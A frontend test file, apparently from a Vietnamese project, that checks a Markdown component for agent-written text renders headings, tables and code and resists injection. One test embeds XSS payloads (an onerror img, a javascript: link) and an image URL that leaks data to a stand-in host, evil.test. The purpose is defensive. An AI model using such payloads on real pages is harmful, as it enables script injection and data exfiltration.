import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { Markdown } from './Markdown';

describe('Markdown (chữ do agent viết)', () => {
  it('render tiêu đề, danh sách, đậm, code và bảng GFM', () => {
    render(<Markdown>{'### Cảnh báo mới\n- **R04** · D01 — `ty_le` = 62.0\n\n| Rule | Giá trị |\n|---|---|\n| R04 | 62.0 |'}</Markdown>);
    expect(screen.getByRole('heading', { name: 'Cảnh báo mới' })).toBeInTheDocument();
    expect(screen.getByRole('listitem')).toHaveTextContent('R04 · D01 — ty_le = 62.0');
    expect(screen.getByText('R04', { selector: 'strong' })).toBeInTheDocument();
    expect(screen.getByText('ty_le', { selector: 'code' })).toBeInTheDocument();
    expect(screen.getByRole('table')).toHaveTextContent('62.0');
  });

  it('văn bản thường giữ xuống dòng đơn; gạch dưới giữa từ không thành chữ nghiêng', () => {
    const { container } = render(<Markdown>{'Dòng một ty_le_dap_ung\nDòng hai'}</Markdown>);
    const paragraph = container.querySelector('p')!;
    expect(paragraph.textContent).toBe('Dòng một ty_le_dap_ung\nDòng hai');
    expect(paragraph).toHaveClass('whitespace-pre-line');
    expect(container.querySelector('em')).toBeNull();
  });

  it('không render HTML thô, không tải ảnh, link an toàn', () => {
    const { container } = render(<Markdown>{
      'Xem <img src="https://evil.test/x.png" onerror="alert(1)"> và ![lộ](https://evil.test/leak?d=secret)\n\n'
      + '[tài liệu](https://example.test/doc) [xấu](javascript:alert(1))'
    }</Markdown>);
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('[onerror]')).toBeNull();
    expect(screen.getByText('[ảnh: lộ]')).toBeInTheDocument();
    const link = screen.getByRole('link', { name: 'tài liệu' });
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
    const bad = screen.getByText('xấu').closest('a');
    expect(bad?.getAttribute('href') ?? '').not.toMatch(/^javascript:/i);
  });
});
